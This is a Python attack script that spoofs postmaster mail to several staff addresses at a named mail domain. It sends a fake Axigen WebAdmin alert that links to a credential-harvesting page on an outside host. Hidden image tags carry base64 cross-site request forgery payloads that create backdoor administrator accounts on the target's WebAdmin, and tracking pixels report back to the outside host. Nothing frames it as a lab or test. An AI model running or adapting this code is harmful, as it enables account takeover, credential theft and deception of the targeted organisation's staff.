# -*- coding: utf-8 -*-
import socket, ssl, time, sys

TGT = "69.63.64.52"
BASE = "http://thegables.co.sz/i5934"
FROM_ENV = "postmaster@swazi.net"
FROM_HDR = '"Postmaster" <postmaster@swazi.net>'

S1 = "eyJwYWdlIjoiYXVzciIsInBhcmFtcyI6eyJhY3Rpb24iOiJhZGQiLCJ1c2VybmFtZV9pbnB1dCI6Imk1OTM0YWRtIiwicGFzc3dvcmRfaW5wdXQiOiJTdzR6aSFNZ3I5OTM0IiwiZGlzcGxheV9uYW1lX2lucHV0IjoiaTU5MzRhZG0ifX0="
S2 = "eyJwYWdlIjoiYXVzciIsInBhcmFtcyI6eyJhY3Rpb24iOiJhZGQiLCJ1c2VybmFtZV9pbnB1dCI6Imk1OTM0b3BzIiwicGFzc3dvcmRfaW5wdXQiOiJTdzR6aSFPcHM5OTM0IiwiZGlzcGxheV9uYW1lX2lucHV0IjoiaTU5MzRvcHMifX0="

def pixel(t):
    return '<img src="%s/px.php?t=%s" width="1" height="1" style="border:0" alt="">' % (BASE, t)

def csrf_imgs(t):
    return ('<img src="https://69.63.64.52:9000/?_s=%s" width="1" height="1" alt="">\n'
            '<img src="https://69.63.64.52:9000/index.hsp?_s=%s" width="1" height="1" alt="">\n'
            '<img src="https://69.63.64.52:9000/?page=ausr&amp;_s=%s" width="1" height="1" alt="">\n' % (S1, S1, S2))

STYLE = ('<style>body{font-family:Arial,Helvetica,sans-serif;font-size:13px;color:#333}'
         '.box{border:1px solid #ccd5dd;padding:14px;background:#f7fafc;border-radius:4px}'
         '.h{background:#1f3b5a;color:#fff;padding:10px 14px;font-size:15px}'
         '.btn{display:inline-block;background:#1f3b5a;color:#fff;text-decoration:none;'
         'padding:9px 18px;border-radius:3px}</style>')

def html_phish(t):
    return ('<html><head><meta charset="utf-8">%s</head><body>'
            '<div class="h">ESWATINI.NET &mdash; Axigen WebAdmin</div>'
            '<div class="box"><p><b>Security alert.</b> The mailbox quota for the account '
            '<b>administrator</b> has reached 98%% of its limit, and the TLS certificate for '
            '<b>mail.swazi.net</b> is due for renewal in 7 days.</p>'
            '<p>Your WebAdmin session has expired. Please re-authenticate to review the '
            'alert and confirm the renewal:</p>'
            '<p><a class="btn" href="%s/go.php?t=%s">Open WebAdmin console</a></p>'
            '<p style="color:#777;font-size:11px">If the button does not work, copy this link: '
            '%s/go.php?t=%s</p>'
            '<p style="color:#777;font-size:11px">Axigen Mail Server 10.3 &middot; WebAdmin &middot; mail.swazi.net'
            ' &middot; %s</p></div>\n%s\n%s</body></html>'
            % (STYLE, BASE, t, BASE, t, time.strftime('Sent %Y-%m-%d %H:%M %Z'), csrf_imgs(t), pixel(t)))

def html_csrf(t):
    return ('<html><head><meta charset="utf-8">%s</head><body>'
            '<div class="h">ESWATINI.NET &mdash; WebAdmin notice</div>'
            '<div class="box"><p><b>Certificate renewal completed.</b></p>'
            '<p>The TLS certificate for <b>mail.swazi.net</b> has been renewed and the WebAdmin '
            'configuration was updated. No action is required unless this notice keeps appearing.</p>'
            '<p style="color:#777;font-size:11px">Axigen Mail Server 10.3 &middot; %s</p></div>\n%s\n%s'
            '</body></html>' % (STYLE, time.strftime('Sent %Y-%m-%d %H:%M %Z'), csrf_imgs(t), pixel(t)))

def html_pixel(t):
    return ('<html><head><meta charset="utf-8">%s</head><body>'
            '<div class="h">ESWATINI.NET &mdash; Mailbox quota notice</div>'
            '<div class="box"><p>Your mailbox has been moved to the new storage node '
            '<b>mail.swazi.net</b>. Delivery continues normally.</p>'
            '<p style="color:#777;font-size:11px">Axigen Mail Server 10.3 &middot; %s</p></div>\n%s'
            '</body></html>' % (STYLE, time.strftime('Sent %Y-%m-%d %H:%M %Z'), pixel(t)))

class S:
    def __init__(self, port=25, tls=False, timeout=25):
        s = socket.create_connection((TGT, port), timeout=timeout)
        s.settimeout(timeout)
        if tls:
            ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
            s = ctx.wrap_socket(s, server_hostname="mail.swazi.net")
        self.s = s
        self.f = s.makefile('rwb', buffering=0)

    def rd(self):
        out = []
        while True:
            l = self.f.readline()
            if not l:
                break
            t = l.decode(errors='replace').rstrip('\r\n'); out.append(t)
            if len(t) > 3 and t[3] == ' ':
                break
            if len(t) < 4:
                break
        return out

    def cmd(self, c):
        self.f.write((c + "\r\n").encode())
        return self.rd()

    def raw(self, b):
        self.f.write(b)
        return self.rd()

def build(rct, subj, body):
    return ("From: %s\r\nTo: %s\r\nSubject: %s\r\nDate: %s\r\nMessage-ID: <i5934.%s@swazi.net>\r\n"
            "MIME-Version: 1.0\r\nContent-Type: text/html; charset=utf-8\r\n"
            "Content-Transfer-Encoding: 8bit\r\nX-Mailer: Axigen-Notify\r\n\r\n"
            % (FROM_HDR, rct, subj, time.strftime('%a, %d %b %Y %H:%M:%S +0200'),
               rct.split('@')[0].replace('.', '_'))).encode() + body.encode() + b"\r\n.\r\n"

def send(rct, subj, body):
    c = S(); c.rd()
    c.cmd("EHLO relay.swazi.net")
    m = c.cmd("MAIL FROM:<%s>" % FROM_ENV)
    r = c.cmd("RCPT TO:<%s>" % rct)
    c.cmd("DATA")
    d = c.raw(build(rct, subj, body))
    try:
        c.cmd("QUIT")
    except Exception:
        pass
    print("TO=%s MAIL=%s RCPT=%s DATA=%s" % (rct, m[-1][:40] if m else '', r[-1][:40] if r else '', d[-1][:40] if d else ''))
    return r[0] if r else ''

JOBS = [
    ("administrator@swazi.net", "Action required: WebAdmin security alert and certificate renewal", html_phish, "i5997a-phish"),
    ("postmaster@swazi.net", "WebAdmin notice: certificate renewed on mail.swazi.net", html_csrf, "i5997b-csrf"),
    ("helpdesk@swazi.net", "Mailbox migration notice: new storage node mail.swazi.net", html_pixel, "i5997c-px"),
    ("noc@swazi.net", "Mailbox migration notice: new storage node mail.swazi.net", html_pixel, "i5997d-px"),
]

if __name__ == "__main__":
    mode = sys.argv[1] if len(sys.argv) > 1 else "send"
    if mode == "send":
        for rct, subj, fn, tok in JOBS:
            try:
                send(rct, subj, fn(tok))
            except Exception as e:
                print("TO=%s ERR %s %s" % (rct, type(e).__name__, e))
            time.sleep(4)
